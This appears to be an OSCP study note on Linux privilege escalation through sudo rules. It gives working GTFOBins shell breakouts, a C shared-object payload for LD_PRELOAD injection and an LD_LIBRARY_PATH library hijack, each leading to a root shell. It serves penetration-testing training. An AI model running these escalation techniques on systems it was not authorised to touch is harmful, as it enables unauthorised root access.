---
title: Sudo abuse
description: Escalate through sudo rules — GTFOBins binary abuse, LD_PRELOAD and
  LD_LIBRARY_PATH env injection, and user-controlled input reaching a shell.
tags:
  - oscp
  - techniques
  - linux
  - privilege-escalation
  - sudo
  - gtfobins
---

# Sudo abuse

[[OSCP/04-Linux-Escalation/README|Phase guide]] · [[OSCP/04-Linux-Escalation/Linux-Privilege-Escalation|Privesc overview]] · find rules with `sudo -l` in [[OSCP/04-Linux-Escalation/Linux-Enumeration|enumeration]]

A permitted sudo command is often the fastest root. Read the exact rule — the binary, allowed arguments, and preserved environment decide the abuse.

## Check what you can run

```bash
sudo -l                    # commands you may run, as whom, and env_keep settings
```

## GTFOBins binary abuse

If a binary is sudo-allowed, check [GTFOBins](https://gtfobins.github.io/) for a `sudo` breakout. Common patterns:

```bash
sudo find . -exec /bin/sh \; -quit      # find -> shell
sudo vim -c ':!/bin/sh'                  # editor -> shell
sudo less /etc/profile                   # then type: !/bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'     # awk -> shell
sudo env /bin/sh                         # env -> shell
```

A binary that reads or writes files as root (e.g. `sudo apache2 -f <file>`, `sudo tee`) is also abusable even without a direct shell.

## LD_PRELOAD injection

If `sudo -l` shows `env_keep+=LD_PRELOAD`, load a malicious shared object into a sudo-run binary:

```c
// shell.c
#include <stdlib.h>
void _init(){ unsetenv("LD_PRELOAD"); setresuid(0,0,0); system("/bin/bash -p"); }
```

```bash
gcc -o shell.so shell.c -shared -fPIC -nostartfiles   # compile the shared object
sudo LD_PRELOAD=/tmp/shell.so <allowed_binary>        # run any sudo-allowed binary -> root shell
```

## LD_LIBRARY_PATH injection

If `env_keep` preserves `LD_LIBRARY_PATH`, supply a malicious copy of a library the binary loads:

```bash
ldd /path/to/binary                                   # identify a loaded .so to shadow
gcc -shared -fPIC -nostartfiles -o /tmp/lib.so evil.c  # evil.c: void _init(){ setuid(0); system("/bin/bash -i"); }
sudo LD_LIBRARY_PATH=/tmp <allowed_binary>            # binary loads your library as root
```

## Prove the chain

Confirm `id` shows `uid=0` (or the target account) after the abuse. Record the exact sudo rule, the technique, and any files/libraries you dropped for cleanup. A sudo rule alone is a lead — show the resulting shell.
